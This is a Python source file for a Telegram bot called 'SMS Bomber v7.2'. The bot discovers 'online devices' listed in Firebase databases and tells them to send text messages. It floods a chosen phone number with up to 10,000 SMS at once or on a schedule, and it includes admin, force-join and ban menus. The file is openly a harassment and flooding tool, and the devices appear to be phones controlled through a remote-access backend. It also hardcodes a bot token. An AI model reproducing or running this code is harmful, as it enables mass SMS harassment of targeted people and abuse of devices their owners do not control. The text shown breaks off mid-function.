"""
 ✨ ꜱᴍꜱ ʙᴏᴍʙᴇʀ ᴠ7.2 — ɴᴇᴏɴ ᴇᴅɪᴛɪᴏɴ ✨
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
• ᴀᴜᴛᴏ-ᴅɪꜱᴄᴏᴠᴇʀ ᴀʟʟ ᴏɴʟɪɴᴇ ᴅᴇᴠɪᴄᴇꜱ ꜰʀᴏᴍ ᴀʟʟ ꜰɪʀᴇʙᴀꜱᴇꜱ
• ᴛʀᴜᴇ ᴘᴀʀᴀʟʟᴇʟ ʙᴀᴛᴄʜ ꜱᴇɴᴅɪɴɢ (ꜱᴇᴍᴀᴘʜᴏʀᴇ ɢᴜᴀʀᴅᴇᴅ)
• ꜱᴄʜᴇᴅᴜʟᴇ ʙᴏᴍʙɪɴɢ — ᴍɪɴᴜᴛᴇꜱ / ʜᴏᴜʀꜱ / ᴅᴀʏꜱ, ᴀᴜᴛᴏ ᴇxᴇᴄᴜᴛɪᴏɴ
• ᴇxᴀᴄᴛ ꜱᴍꜱ ᴄᴏᴜɴᴛ ᴅᴇʟɪᴠᴇʀʏ + ʀᴇᴀʟ-ᴛɪᴍᴇ ᴛᴇʟᴇᴍᴇᴛʀʏ
• ᴀɴɪᴍᴀᴛᴇᴅ ᴘʀᴇᴍɪᴜᴍ ᴇᴍᴏᴊɪ ᴇᴠᴇʀʏᴡʜᴇʀᴇ
• ʀᴇᴀʟ ʙᴜᴛᴛᴏɴ ᴄᴏʟᴏᴜʀꜱ (ʙᴏᴛ ᴀᴘɪ 9.4 `style`) + ᴇᴍᴏᴊɪ ʙᴜᴛᴛᴏɴ ɪᴄᴏɴꜱ
• ᴜᴘ ᴛᴏ 20 ꜰᴏʀᴄᴇ-ᴊᴏɪɴ ᴄʜᴀɴɴᴇʟꜱ, ᴍᴜʟᴛɪ-ʟɪɴᴇ ᴘᴀꜱᴛᴇ
• ʙᴜʟᴋ ɴᴏᴅᴇ ɪᴍᴘᴏʀᴛ ꜰʀᴏᴍ .ᴛxᴛ (ᴏɴᴇ ɴᴏᴅᴇ ᴘᴇʀ ʟɪɴᴇ)
• ꜱᴇʟꜰ-ʜᴇᴀʟɪɴɢ ᴇᴍᴏᴊɪ ꜰᴀʟʟʙᴀᴄᴋ (ɴᴏ ᴍᴏʀᴇ DOCUMENT_INVALID)

REQUIRES  aiogram >= 3.30  ·  Bot API 9.4+
          button icons need Telegram Premium on the bot owner's account
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
"""

import asyncio
import html
import io
import json
import logging
import os
import re
import time
from datetime import datetime, timedelta
from typing import Dict, List, Optional

import aiohttp
from aiogram import Bot, Dispatcher, F, Router, types
from aiogram.client.default import DefaultBotProperties
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramBadRequest
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, LinkPreviewOptions

# ════════════════════════════════════════════════════════════
# LOGGING
# ════════════════════════════════════════════════════════════
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
)
log = logging.getLogger("SMSBomber")

# ════════════════════════════════════════════════════════════
# CONFIG
# ════════════════════════════════════════════════════════════
BOT_TOKEN = "9283457995:AAFIrJXTy_YO3vA9yQ7jDsmxVYm5avozEUc"
OWNER_ID = 6271039736
DATA_FILE = "bomber_data.json"
VERSION = "v7.2"
MAX_CONCURRENT = 500
SEND_BATCH = 50
MAX_COUNT = 10000
MAX_FJ = 20              # force-join channel ceiling
MAX_NODES = 500          # hard ceiling on registered nodes
MAX_UPLOAD_BYTES = 512 * 1024   # .txt import size cap
NO_PREVIEW = LinkPreviewOptions(is_disabled=True)

# ════════════════════════════════════════════════════════════
# SMALL CAPS
# ════════════════════════════════════════════════════════════
SC_MAP = {
    'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ꜰ', 'g': 'ɢ',
    'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ',
    'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ',
    'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ',
}


def sc(text: str) -> str:
    """Small-caps a string while leaving existing HTML tags untouched."""
    if not isinstance(text, str):
        return str(text)
    parts = re.split(r'(<[^>]+>)', text)
    for i in range(0, len(parts), 2):
        parts[i] = "".join(SC_MAP.get(c.lower(), c) for c in parts[i])
    return "".join(parts)


def esc(value) -> str:
    """Escape user-supplied text for HTML parse mode."""
    return html.escape(str(value), quote=False)


# ════════════════════════════════════════════════════════════
# ANIMATED (PREMIUM) EMOJI — VERIFIED IDs ONLY
#   None = no verified document, renders as plain unicode.
#   Fallbacks are single code points on purpose: Telegram
#   rejects compound/ZWJ fallbacks with ENTITY_TEXT_INVALID.
#   Discover your own IDs with @GetEmojiIdBot.
# ════════════════════════════════════════════════════════════
USE_PREMIUM_EMOJI = True

EMOJI = {
    "comet":     ("☄️", "5224607267797606837"),
    "shield":    ("🛡", "5251203410396458957"),
    "cat":       ("🐈", "6284833697300488129"),
    "kiss":      ("😽", "6204032821158223301"),
    "rocket":    ("🚀", "5361930420361378687"),
    "download":  ("📥", "5386367538735104399"),
    "profile":   ("👤", "5879770735999717115"),
    "gift":      ("🎁", "5361649430715972984"),
    "card":      ("💳", "5927169041595634481"),
    "help":      ("❓", "5436113877181941026"),
    "chart":     ("📊", "5231200819986047254"),
    "users":     ("👥", "5942877472163892475"),
    "logs":      ("📜", "5877597667231534929"),
    "mega":      ("📢", "5291895124559671372"),
    "save":      ("💾", "5300960529211231605"),
    "link":      ("🔗", "5271604874419647061"),
    "gear":      ("⚙️", "5301153991718112914"),
    "trophy":    ("🏆", "5345892905103932200"),
    "plus":      ("➕", "5397916757333654639"),
    "ban":       ("🚫", "5260293700088511294"),
    "mail":      ("✉️", "5253742260054409879"),
    "refresh":   ("♻️", "5375338737028841420"),
    "check":     ("✅", "5206607081334906820"),
    "cross":     ("❌", "5210952531676504517"),
    "warn":      ("⚠️", "5447644880824181073"),
    "star":      ("⭐", "5438496463044752972"),
    "fire":      ("🔥", "5424972470023104089"),
    "robot":     ("🤖", "5465277190453085073"),
    "key":       ("🔑", "6005570495603282482"),
    "id":        ("🆔", "5298506092840522637"),
    "cal":       ("📅", "5413879192267805083"),
    "lock":      ("🔐", "5296369303661067030"),
    "clock":     ("🕐", "5330157467781312171"),
    "hourglass": ("⏳", "5429455831764584284"),
    "sand":      ("⌛", "5215654533023180016"),
    "sparkle":   ("✨", "5217818964612108191"),
    "doc":       ("📄", "5409348534346483057"),
    "file":      ("📎", "5300983593185611753"),
    "coin":      ("💰", "5226506442206384501"),
    "crown":     ("👑", "5348306023889254367"),
    "bell":      ("🔔", "5458603043203327669"),
    "trash":     ("🗑", "5879896690210639947"),
    "back":      ("↩️", "5875082500023258804"),
    "info":      ("ℹ️", "5323442290708985472"),
    "bolt":      ("⚡", "5220195537520711716"),
    "party":     ("🎉", "5201730588351945766"),
    "search":    ("🔎", "5874960879434338403"),
    "photo":     ("🖼", "5258011929993026890"),
}

_TG_EMOJI_RE = re.compile(r'<tg-emoji[^>]*>(.*?)</tg-emoji>', re.S)


def pe(key: str) -> str:
    """Animated emoji, or its plain fallback when unknown/disabled."""
    glyph, eid = EMOJI.get(key, ("", None))
    if not USE_PREMIUM_EMOJI or not eid:
        return glyph
    return f'<tg-emoji emoji-id="{eid}">{glyph}</tg-emoji>'


def icon_id(key: Optional[str]) -> Optional[str]:
    """Raw custom-emoji id for a button face icon."""
    if not key or not USE_PREMIUM_EMOJI:
        return None
    return EMOJI.get(key, (None, None))[1]


def strip_premium(text: str) -> str:
    """Collapse every <tg-emoji> tag down to its fallback glyph."""
    return _TG_EMOJI_RE.sub(r'\1', text)


# ════════════════════════════════════════════════════════════
# BUTTON SPECS — real colours via Bot API 9.4 `style`
#   primary = blue · success = green · danger = red
#   `icon` puts a custom emoji on the button face.
# ════════════════════════════════════════════════════════════
P = "primary"
S = "success"
D = "danger"


def b(text: str, cb: str, style: Optional[str] = None, icon: Optional[str] = None) -> dict:
    return {"text": sc(text), "cb": cb, "style": style, "icon": icon_id(icon)}


def ub(text: str, url: str, style: Optional[str] = None, icon: Optional[str] = None) -> dict:
    return {"text": sc(text), "url": url, "style": style, "icon": icon_id(icon)}


def kb(rows: list) -> InlineKeyboardMarkup:
    keyboard = []
    for row in rows:
        btn_row = []
        for item in row:
            btn_row.append(types.InlineKeyboardButton(
                text=item["text"],
                callback_data=item.get("cb"),
                url=item.get("url"),
                style=item.get("style"),
                icon_custom_emoji_id=item.get("icon"),
            ))
        if btn_row:
            keyboard.append(btn_row)
    return InlineKeyboardMarkup(inline_keyboard=keyboard)


def chunked(items: list, size: int = 2) -> list:
    """Split a flat button list into rows of `size`."""
    return [items[i:i + size] for i in range(0, len(items), size)]


def back(cb: str = "home") -> InlineKeyboardMarkup:
    return kb([[b("ʙᴀᴄᴋ", cb, P, "back")]])


def cancel_kb(cb: str = "home") -> InlineKeyboardMarkup:
    return kb([[b("ᴄᴀɴᴄᴇʟ", cb, D, "cross")]])


# ════════════════════════════════════════════════════════════
# SELF-HEALING SESSION
#   A retired or wrong emoji-id would otherwise hard-fail every
#   send. On DOCUMENT_INVALID we disable premium emoji process
#   wide, strip the tags, drop button icons and retry once.
# ════════════════════════════════════════════════════════════
class SafeSession(AiohttpSession):
    async def make_request(self, bot, method, timeout=None):
        try:
            return await super().make_request(bot, method, timeout)
        except TelegramBadRequest as exc:
            if "DOCUMENT_INVALID" not in str(exc):
                raise

            global USE_PREMIUM_EMOJI
            USE_PREMIUM_EMOJI = False
            log.warning("custom emoji rejected — falling back to plain unicode")

            patch = {}
            for field in ("text", "caption"):
                value = getattr(method, field, None)
                if isinstance(value, str) and "tg-emoji" in value:
                    patch[field] = strip_premium(value)

            markup = getattr(method, "reply_markup", None)
            if isinstance(markup, InlineKeyboardMarkup):
                stripped = [
                    [cell.model_copy(update={"icon_custom_emoji_id": None}) for cell in row]
                    for row in markup.inline_keyboard
                ]
                patch["reply_markup"] = markup.model_copy(update={"inline_keyboard": stripped})

            if not patch:
                raise
            return await super().make_request(bot, method.model_copy(update=patch), timeout)


# ════════════════════════════════════════════════════════════
# UI FRAMES
# ════════════════════════════════════════════════════════════
def styled_box(title: str, body: str, icon: str = "sparkle") -> str:
    return (
        "╭─━━━━━━━━━━━━━━━━━━━━━━━─╮\n"
        f"┃ {pe(icon)} <b>{sc(title)}</b>\n"
        "┣─━━━━━━━━━━━━━━━━━━━━━━━┤\n"
        f"{body}\n"
        "╰─━━━━━━━━━━━━━━━━━━━━━━━─╯"
    )


def bar(done: int, total: int, length: int = 14) -> str:
    filled = int(length * done / total) if total else 0
    return "▰" * filled + "▱" * (length - filled)


SPINNER = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]


async def animate(msg: types.Message, text: str, cycles: int = 8) -> None:
    """Small loading animation; safe to interrupt."""
    for i in range(cycles):
        try:
            await msg.edit_text(f"<code>{SPINNER[i % 10]}</code> {text}",
                                parse_mode=ParseMode.HTML, link_preview_options=NO_PREVIEW)
        except Exception:
            pass
        await asyncio.sleep(0.18)


# ════════════════════════════════════════════════════════════
# FORCE JOIN
# ════════════════════════════════════════════════════════════
def channel_url(ch: str) -> str:
    if ch.startswith("http"):
        return ch
    return "https://t.me/" + ch.lstrip("@")


async def check_fj(bot: Bot, user_id: int, channels: list) -> bool:
    """Unverifiable channels are treated as passed so nobody gets locked out."""
    for ch in channels:
        try:
            member = await bot.get_chat_member(ch, user_id)
            if str(member.status) in ("left", "kicked"):
                return False
        except Exception as exc:
            log.warning("force-join check failed for %s: %s", ch, exc)
    return True


async def send_fj_ui(event, channels: list) -> None:
    body = sc("ᴊᴏɪɴ ᴛʜᴇꜱᴇ ᴄʜᴀɴɴᴇʟꜱ, ᴛʜᴇɴ ʜɪᴛ ᴠᴇʀɪꜰʏ.\n\n")
    rows = []
    for i, ch in enumerate(channels):
        body += f"{pe('link')} <code>{esc(ch)}</code>\n"
        rows.append([ub(f"ᴊᴏɪɴ ᴄʜᴀɴɴᴇʟ {i + 1}", channel_url(ch), P, "link")])
    rows.append([b("ᴠᴇʀɪꜰʏ ᴍᴇᴍʙᴇʀꜱʜɪᴘ", "fj:verify", S, "check")])
    text = styled_box("ᴍᴀɴᴅᴀᴛᴏʀʏ ꜱᴜʙꜱᴄʀɪᴘᴛɪᴏɴ", body, "lock")
    markup = kb(rows)
    if isinstance(event, types.Message):
        await event.answer(text, reply_markup=markup,
                           parse_mode=ParseMode.HTML, link_preview_options=NO_PREVIEW)
    else:
        await event.message.edit_text(text, reply_markup=markup,
                                      parse_mode=ParseMode.HTML, link_preview_options=NO_PREVIEW)


# ════════════════════════════════════════════════════════════
# FSM — every flow gets its OWN state (no collisions)
# ════════════════════════════════════════════════════════════
class Form(StatesGroup):
    fb_url = State()
    fb_api = State()
    fb_file = State()
    bomb_number = State()
    bomb_message = State()
    bomb_count = State()
    sched_number = State()
    sched_message = State()
    sched_count = State()
    sched_delay = State()
    sched_name = State()
    fj_channel = State()
    admin_id = State()
    ban_id = State()


# ════════════════════════════════════════════════════════════
# STORAGE
# ════════════════════════════════════════════════════════════
def default_data() -> dict:
    return {
        "admins": [OWNER_ID],
        "firebases": [],
        "banned": [],
        "schedules": [],
        "force_join": [],
        "stats": {"total_sent": 0, "total_failed": 0, "total_bombings": 0},
    }


def load() -> dict:
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception as exc:
            log.error("corrupt data file: %s", exc)
            return default_data()
        for key, val in default_data().items():
            data.setdefault(key, val)
        return data
    return default_data()


def save(data: dict) -> None:
    tmp = DATA_FILE + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)
    os.replace(tmp, DATA_FILE)


def is_admin(uid: int, data: dict) -> bool:
    return uid == OWNER_ID or uid in data.get("admins", [])


def is_banned(uid: int, data: dict) -> bool:
    return uid in data.get("banned", [])


# ════════════════════════════════════════════════════════════
# NODE LINE PARSER
#   Accepts  url  ·  url|api_key  ·  url,api_key  ·  url<TAB>key
#   '#' and '//' start a comment line.
# ════════════════════════════════════════════════════════════
_NODE_SEPS = ("|", "\t", ";", ",")


def parse_node_line(raw: str) -> Optional[dict]:
    line = raw.strip()
    if not line or line.startswith("#") or line.startswith("//"):
        return None
    url, key = line, ""
    for sep in _NODE_SEPS:
        if sep in line:
            url, _, key = line.partition(sep)
            break
    url = url.strip().rstrip("/")
    key = key.strip()
    if key.lower() in ("", "skip", "-", "none", "null"):
        key = ""
    if not url.startswith("https://") or len(url) < 12:
        return None
    return {"url": url, "api_key": key}


def new_node_id(taken: set) -> str:
    """Monotonic-ish id that can't collide inside one import batch."""
    base = int(time.time() * 1000)
    candidate = str(base)
    while candidate in taken:
        base += 1
        candidate = str(base)
    taken.add(candidate)
    return candidate


# ════════════════════════════════════════════════════════════
# FIREBASE LAYER
# ════════════════════════════════════════════════════════════
_session: Optional[aiohttp.ClientSession] = None


def session() -> aiohttp.ClientSession:
    global _session
    if _session is None or _session.closed:
        _session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=15),
            connector=aiohttp.TCPConnector(limit=MAX_CONCURRENT + 50),
        )
    return _session


async def close_session() -> None:
    global _session
    if _session and not _session.closed:
        await _session.close()
    _session = None


async def fb_get(base: str, path: str, api_key: str = "") -> dict:
    url = base.rstrip("/") + path
    if api_key:
        url += f"?auth={api_key}"
    try:
        async with session().get(url) as resp:
            if resp.status == 200:
                txt = await resp.text()
                return {} if txt in ("null", "") else json.loads(txt)
            log.warning("fb_get %s -> %s", path, resp.status)
    except Exception as exc:
        log.error("fb_get error: %s", exc)
    return {}


async def fb_put(base: str, path: str, payload: dict, api_key: str = "") -> bool:
    url = base.rstrip("/") + path
    if api_key:
        url += f"?auth={api_key}"
    for attempt in range(3):
        try:
            async with session().put(url, json=payload) as resp:
                if 200 <= resp.status < 300:
                    return True
                log.warning("fb_put %s -> %s", path, resp.status)
        except Exception as exc:
            log.warning("fb_put error (try %s): %s", attempt + 1, exc)
        await asyncio.sleep(0.4 * (attempt + 1))
    return False


# ════════════════════════════════════════════════════════════
# DEVICE DISCOVERY
# ════════════════════════════════════════════════════════════
ONLINE_FLAGS = ("isOnline", "online", "connected", "status")
ONLINE_VALUES = (True, 1, "online", "active", "true")


def is_device_online(device: dict) -> bool:
    return any(device.get(flag) in ONLINE_VALUES for flag in ONLINE_FLAGS)


async def discover_online_devices(fb: dict) -> List[dict]:
    data = await fb_get(fb["url"], "/clients.json", fb.get("api_key", ""))
    if not isinstance(data, dict):
        return []
    found = []
    for device_id, info in data.items():
        if not isinstance(info, dict) or not is_device_online(info):
            continue
        sims = info.get("sims") or [{"simSlotIndex": 0, "phoneNumber": info.get("phoneNumber", "")}]
        for sim in sims:
            found.append({
                "fb_id": fb["id"],
                "fb_url": fb["url"],
                "api_key": fb.get("api_key", ""),
                "device_id": device_id,
                "device_name": info.get("deviceName", device_id),
                "sim_slot": sim.get("simSlotIndex", 0),
                "phone_number": sim.get("phoneNumber", ""),
                "battery": info.get("battery", 0),
            })
    return found


async def discover_all_devices(firebases: List[dict]) -> List[dict]:
    results = await asyncio.gather(*(discover_online_devices(fb) for fb in firebases),
                                   return_exceptions=True)
    devices = []
    for res in results:
        if isinstance(res, list):
            devices.extend(res)
        elif isinstance(res, Exception):
            log.error("discovery error: %s", res)
    return devices


async def send_single_sms(device: dict, to: str, message: str) -> bool:
    payload = {
        "from": device["sim_slot"],
        "to": to.strip(),
        "message": message.strip(),
        "isSended": False,
        "timestamp": int(time.time()),
        "deviceId": device["device_id"],
        "simSlot": device["sim_slot"],
    }
    return await fb_put(device["fb_url"],
                        f"/clients/{device['device_id']}/webhookEvent/sendSms.json",
                        payload, device.get("api_key", ""))


# ════════════════════════════════════════════════════════════
# BOMBING ENGINE
# ════════════════════════════════════════════════════════════
_tasks: Dict[int, asyncio.Task] = {}
_status: Dict[int, dict] = {}


async def bomber_worker(bot: Bot, user_id: int, number: str, message: str, count: int) -> None:
    data = load()
    firebases = data.get("firebases", [])
    if not firebases:
        await bot.send_message(user_id, styled_box("ᴀʙᴏʀᴛ", sc("ɴᴏ ꜰɪʀᴇʙᴀꜱᴇ ɴᴏᴅᴇꜱ."), "cross"),
                               parse_mode=ParseMode.HTML)
        return

    status_msg = await bot.send_message(user_id, sc("ꜱᴄᴀɴɴɪɴɢ ɴᴏᴅᴇꜱ..."),
                                        parse_mode=ParseMode.HTML)
    await animate(status_msg, sc("ꜱᴄᴀɴɴɪɴɢ ɴᴏᴅᴇꜱ..."))

    devices = await discover_all_devices(firebases)
    if not devices:
        await status_msg.edit_text(styled_box("ᴀʙᴏʀᴛ", sc("ɴᴏ ᴏɴʟɪɴᴇ ᴅᴇᴠɪᴄᴇꜱ."), "cross"),
                                   parse_mode=ParseMode.HTML)
        return

    total_dev = len(devices)
    await status_msg.edit_text(
        styled_box("ʟᴏᴄᴋᴇᴅ ᴏɴ", (
            f"{pe('robot')} {sc('ᴅᴇᴠɪᴄᴇꜱ')}: <b>{total_dev}</b>\n"
            f"{pe('search')} {sc('ᴄᴏᴜɴᴛ')}: <b>{count}</b>\n"
            f"{pe('mail')} {sc('ᴛᴀʀɢᴇᴛ')}: <code>{esc(number)}</code>\n\n"
            f"<i>{sc('ꜰɪʀɪɴɢ...')}</i>"), "comet"),
        parse_mode=ParseMode.HTML)

    sent = failed = 0
    started = time.time()
    last_edit = 0.0
    _status[user_id] = {"total": count, "sent": 0, "failed": 0, "devices": total_dev,
                        "start": started, "running": True, "number": number}
    stopped = False

    try:
        for start in range(0, count, SEND_BATCH):
            chunk_size = min(SEND_BATCH, count - start)
            chunk = [devices[(start + k) % total_dev] for k in range(chunk_size)]
            results = await asyncio.gather(
                *(send_single_sms(dev, number, message) for dev in chunk),
                return_exceptions=True)
            for res in results:
                if res is True:
                    sent += 1
                else:
                    failed += 1

            _status[user_id]["sent"] = sent
            _status[user_id]["failed"] = failed
            done = sent + failed
            now = time.time()

            if now - last_edit >= 1.5 or done >= count:
                last_edit = now
                pct = int(done / count * 100)
                try:
                    await status_msg.edit_text(
                        styled_box("ʙᴏᴍʙɪɴɢ", (
                            f"{pe('mail')} <code>{esc(number)}</code>\n"
                            f"{pe('check')} {sc('ꜱᴇɴᴛ')}: <b>{sent}</b>  "
                            f"{pe('cross')} {sc('ꜰᴀɪʟᴇᴅ')}: <b>{failed}</b>\n"
                            f"{pe('chart')} <code>{bar(done, count)}</code> {pct}%\n"
                            f"{pe('clock')} {int(now - started)}s\n\n"
                            f"<i>{sc('/stop ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "bolt"),
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass

            await asyncio.sleep(0)
    except asyncio.CancelledError:
        stopped = True

    _status[user_id]["running"] = False
    total_done = sent + failed
    rate = round(sent / total_done * 100, 1) if total_done else 0.0

    data = load()
    data["stats"]["total_sent"] += sent
    data["stats"]["total_failed"] += failed
    data["stats"]["total_bombings"] += 1
    save(data)

    report = (
        f"{pe('mail')} <code>{esc(number)}</code>\n"
        f"{pe('check')} {sc('ꜱᴇɴᴛ')}: <b>{sent}</b>\n"
        f"{pe('cross')} {sc('ꜰᴀɪʟᴇᴅ')}: <b>{failed}</b>\n"
        f"{pe('trophy')} {sc('ꜱᴜᴄᴄᴇꜱꜱ')}: <b>{rate}%</b>\n"
        f"{pe('clock')} {sc('ᴛɪᴍᴇ')}: {int(time.time() - started)}s")

    try:
        if stopped:
            await bot.send_message(user_id, styled_box("ꜱᴛᴏᴘᴘᴇᴅ", report, "ban"),
                                   parse_mode=ParseMode.HTML)
        else:
            await bot.send_message(user_id, styled_box("ᴍɪꜱꜱɪᴏɴ ᴄᴏᴍᴘʟᴇᴛᴇ", report, "party"),
                                   parse_mode=ParseMode.HTML)
    except Exception:
        pass

    _tasks.pop(user_id, None)


async def start_bombing(bot: Bot, user_id: int, number: str, message: str, count: int) -> None:
    if user_id in _tasks and not _tasks[user_id].done():
        _tasks[user_id].cancel()
        await asyncio.sleep(0.4)
    _tasks[user_id] = asyncio.create_task(bomber_worker(bot, user_id, number, message, count))


def stop_bombing(user_id: int) -> bool:
    task = _tasks.pop(user_id, None)
    if task and not task.done():
        task.cancel()
        return True
    return False


# ════════════════════════════════════════════════════════════
# SCHEDULER
# ════════════════════════════════════════════════════════════
_sched_running = False
_sched_task: Optional[asyncio.Task] = None


def parse_delay(text: str) -> int:
    """'90m' / '2h30m' / '1d' / '45' (minutes) -> seconds."""
    text = text.strip().lower().replace(" ", "")
    total = 0
    for value, unit in re.findall(r'(\d+)([dhm])', text):
        total += int(value) * {"d": 86400, "h": 3600, "m": 60}[unit]
    if total:
        return total
    if text.isdigit():
        return int(text) * 60
    return 0


def fmt_delay(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    if seconds < 3600:
        return f"{seconds // 60}m"
    if seconds < 86400:
        return f"{seconds // 3600}h {(seconds % 3600) // 60}m"
    return f"{seconds // 86400}d {(seconds % 86400) // 3600}h"


async def sched_loop(bot: Bot) -> None:
    global _sched_running
    while _sched_running:
        try:
            data = load()
            dirty = False
            for job in data.get("schedules", []):
                if job.get("status") != "pending":
                    continue
                try:
                    due = datetime.fromisoformat(job["time"])
                except Exception:
                    job["status"] = "done"
                    dirty = True
                    continue
                if datetime.now() >= due:
                    job["status"] = "done"
                    dirty = True
                    uid = job.get("user_id", OWNER_ID)
                    try:
                        await bot.send_message(
                            uid,
                            styled_box("ꜱᴄʜᴇᴅᴜʟᴇ ꜰɪʀᴇᴅ", (
                                f"{pe('mail')} <code>{esc(job['number'])}</code>\n"
                                f"{pe('refresh')} {sc('ᴄᴏᴜɴᴛ')}: <b>{job['count']}</b>"), "clock"),
                            parse_mode=ParseMode.HTML)
                    except Exception:
                        pass
                    await start_bombing(bot, uid, job["number"], job["message"], job["count"])
            if dirty:
                save(data)
            await asyncio.sleep(10)
        except Exception as exc:
            log.error("scheduler error: %s", exc)
            await asyncio.sleep(20)


async def start_scheduler(bot: Bot) -> None:
    global _sched_running, _sched_task
    if _sched_running:
        return
    _sched_running = True
    _sched_task = asyncio.create_task(sched_loop(bot))


async def stop_scheduler() -> None:
    global _sched_running, _sched_task
    _sched_running = False
    if _sched_task:
        _sched_task.cancel()


# ════════════════════════════════════════════════════════════
# MENUS
# ════════════════════════════════════════════════════════════
def home_text(data: dict) -> str:
    pending = len([s for s in data.get("schedules", []) if s.get("status") == "pending"])
    return styled_box("ꜱᴍꜱ ʙᴏᴍʙᴇʀ ɢᴀᴛᴇᴡᴀʏ", (
        f"{pe('comet')} {sc('ᴍᴜʟᴛɪ-ᴅᴇᴠɪᴄᴇ ꜱᴛʀɪᴋᴇ ᴇɴɢɪɴᴇ')}\n"
        f"{pe('mega')} {sc('ɴᴏᴅᴇꜱ')}: <b>{len(data.get('firebases', []))}</b>  "
        f"{pe('cal')} {sc('ᴊᴏʙꜱ')}: <b>{pending}</b>\n\n"
        f"<i>{sc('ᴘɪᴄᴋ ᴀɴ ᴀᴄᴛɪᴏɴ ʙᴇʟᴏᴡ · /stop ᴄᴀɴᴄᴇʟꜱ ᴀ ʀᴜɴ')}</i>"), "rocket")


def main_menu(uid: int, data: dict) -> InlineKeyboardMarkup:
    rows = []
    if is_admin(uid, data):
        rows.append([b("ᴀᴅᴍɪɴ ᴄᴏɴꜱᴏʟᴇ", "admin:panel", P, "shield")])
    rows.append([b("ꜱᴛᴀʀᴛ ʙᴏᴍʙɪɴɢ", "bomb:start", S, "comet")])
    rows.append([b("ᴍʏ ꜱᴛᴀᴛꜱ", "stats:show", P, "chart"),
                 b("ʟɪᴠᴇ ɴᴏᴅᴇꜱ", "status:show", P, "search")])
    rows.append([b("ʜᴇʟᴘ", "help:show", P, "help")])
    return kb(rows)


def admin_menu(data: dict) -> InlineKeyboardMarkup:
    return kb([
        [b("ᴀᴅᴅ ɴᴏᴅᴇ", "admin:fb_add", S, "plus"),
         b("ɪᴍᴘᴏʀᴛ ᴛxᴛ", "admin:fb_import", S, "download")],
        [b("ɴᴏᴅᴇ ʟɪꜱᴛ", "admin:fb_list", P, "logs")],
        [b("ꜱᴄʜᴇᴅᴜʟᴇ", "admin:schedule", P, "cal"),
         b("ᴊᴏʙ ʟɪꜱᴛ", "admin:schedule_list", P, "hourglass")],
        [b(f"ꜰᴏʀᴄᴇ ᴊᴏɪɴ ({len(data.get('force_join', []))}/{MAX_FJ})", "admin:fj", P, "lock")],
        [b("ʟɪᴠᴇ ɴᴏᴅᴇꜱ", "admin:status", P, "search"),
         b("ɢʟᴏʙᴀʟ ꜱᴛᴀᴛꜱ", "admin:stats", P, "chart")],
        [b("ᴀᴅᴍɪɴꜱ", "admin:admins", S, "users")],
        [b("ʙᴀɴ", "admin:ban", D, "ban"), b("ᴜɴʙᴀɴ", "admin:unban", S, "check")],
        [b("ʙᴀᴄᴋ", "home", P, "back")],
    ])


# ════════════════════════════════════════════════════════════
# ROUTER
# ════════════════════════════════════════════════════════════
R = Router()


@R.message(Command("start"))
async def cmd_start(msg: types.Message, state: FSMContext) -> None:
    await state.clear()
    uid = msg.from_user.id
    data = load()
    if not await check_fj(msg.bot, uid, data.get("force_join", [])):
        return await send_fj_ui(msg, data.get("force_join", []))
    if is_banned(uid, data):
        return await msg.answer(f"{pe('ban')} {sc('ʏᴏᴜ ᴀʀᴇ ʙᴀɴɴᴇᴅ.')}",
                                parse_mode=ParseMode.HTML)
    await msg.answer(home_text(data), reply_markup=main_menu(uid, data),
                     parse_mode=ParseMode.HTML, link_preview_options=NO_PREVIEW)


@R.message(Command("stop"))
async def cmd_stop(msg: types.Message) -> None:
    if stop_bombing(msg.from_user.id):
        await msg.answer(styled_box("ꜱᴛᴏᴘᴘᴇᴅ", sc("ꜱᴛʀɪᴋᴇ ᴀʙᴏʀᴛᴇᴅ."), "ban"),
                         parse_mode=ParseMode.HTML)
    else:
        await msg.answer(f"{pe('info')} {sc('ɴᴏᴛʜɪɴɢ ɪꜱ ʀᴜɴɴɪɴɢ.')}",
                         parse_mode=ParseMode.HTML)


@R.message(Command("cancel"))
async def cmd_cancel(msg: types.Message, state: FSMContext) -> None:
    await state.clear()
    await msg.answer(f"{pe('cross')} {sc('ᴄᴀɴᴄᴇʟʟᴇᴅ. ᴜꜱᴇ /start ᴛᴏ ʀᴇᴛᴜʀɴ.')}",
                     parse_mode=ParseMode.HTML)


@R.message(Command("premium"))
async def cmd_premium(msg: types.Message) -> None:
    global USE_PREMIUM_EMOJI
    if not is_admin(msg.from_user.id, load()):
        return await msg.answer(f"{pe('ban')} {sc('ᴀᴅᴍɪɴꜱ ᴏɴʟʏ.')}", parse_mode=ParseMode.HTML)
    parts = msg.text.split()
    arg = parts[1].lower() if len(parts) > 1 else "toggle"
    if arg in ("on", "off"):
        USE_PREMIUM_EMOJI = arg == "on"
    else:
        USE_PREMIUM_EMOJI = not USE_PREMIUM_EMOJI
